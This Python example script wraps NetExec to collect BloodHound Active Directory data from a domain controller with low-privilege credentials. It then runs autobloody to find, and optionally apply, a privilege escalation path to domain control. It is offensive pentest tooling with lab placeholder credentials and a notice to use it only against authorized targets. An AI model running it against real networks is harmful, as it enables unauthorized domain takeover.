"""
End-to-end example: collect BloodHound data with NetExec, then feed it to autobloody.

Prerequisites
-------------
1. NetExec installed (`pipx install netexec` or `apt install netexec`)
2. autobloody installed (`pip install autobloody`)
3. A running BloodHound / Neo4j instance with data imported
   (or use the BloodHound GUI to import the JSON files produced by nxc)

Typical workflow
----------------
1. Run nxc_bloodhound → produces *.json files in the current directory
2. Zip them and import into BloodHound (GUI or bloodhound-python ingest)
3. Once Neo4j is populated, call autobloody_run with the source/target names

This script shows both steps using the toolkit wrappers.
Use only against authorized targets.
"""
from __future__ import annotations

import os
import zipfile
from pathlib import Path

import netexec_tool
import autobloody_tool


def collect_and_zip(host: str, username: str, password: str, collection: str = "All") -> str:
    """Collect BloodHound data and zip the resulting JSON files."""
    print("[*] Collecting BloodHound data via NetExec...")
    result = netexec_tool.nxc_bloodhound(host, username, password, collection)
    print(result.get("stdout", ""))
    if result.get("returncode", 1) != 0:
        print("[!] Collection failed:")
        print(result.get("stderr", ""))
        return ""

    # Zip any new *.json files
    json_files = list(Path(".").glob("*.json"))
    if not json_files:
        print("[!] No JSON files produced.")
        return ""

    zip_path = "bloodhound_data.zip"
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        for f in json_files:
            zf.write(f)
            print(f"  added {f}")
    print(f"[*] Created {zip_path} — import this into BloodHound / Neo4j.")
    return zip_path


def run_autobloody(
    host: str,
    dbsource: str,
    dbtarget: str,
    dbpassword: str,
    domain: str = "",
    username: str = "",
    password: str = "",
    dburi: str = "bolt://localhost:7687",
    yes: bool = False,
) -> dict:
    """Run autobloody against a populated Neo4j."""
    print(f"[*] Running autobloody: {dbsource} → {dbtarget}")
    result = autobloody_tool.autobloody_run(
        host=host,
        dbsource=dbsource,
        dbtarget=dbtarget,
        dbpassword=dbpassword,
        domain=domain,
        username=username,
        password=password,
        dburi=dburi,
        yes=yes,
    )
    print(result.get("stdout", ""))
    if result.get("returncode", 1) != 0:
        print("[!] autobloody failed:")
        print(result.get("stderr", ""))
    return result


if __name__ == "__main__":
    # ---- edit these for your lab ----
    DC = "10.10.11.100"
    DOMAIN = "corp.local"
    USER = "lowpriv"
    PASS = "Password123!"
    NEO4J_PASSWORD = "bloodhoundcommunityedition"  # default for BloodHound CE

    # 1. Collect
    zip_file = collect_and_zip(DC, USER, PASS, collection="DCOnly")  # DCOnly is faster for first run
    if not zip_file:
        raise SystemExit(1)

    print("\n[!] Manual step: import bloodhound_data.zip into BloodHound / Neo4j")
    print("    (BloodHound GUI → Upload Data, or bloodhound-python ingest)")
    input("Press Enter once Neo4j is populated...")

    # 2. Pathfind (example — adjust source/target to real BloodHound names)
    # BloodHound names are usually UPN-style and case-sensitive
    SOURCE = f"{USER}@{DOMAIN.upper()}"
    TARGET = DOMAIN.upper()  # or a specific computer / domain object

    run_autobloody(
        host=DC,
        dbsource=SOURCE,
        dbtarget=TARGET,
        dbpassword=NEO4J_PASSWORD,
        domain=DOMAIN,
        username=USER,
        password=PASS,
        dburi="bolt://localhost:7687",
        yes=False,  # set True only when you want it to apply the path
    )
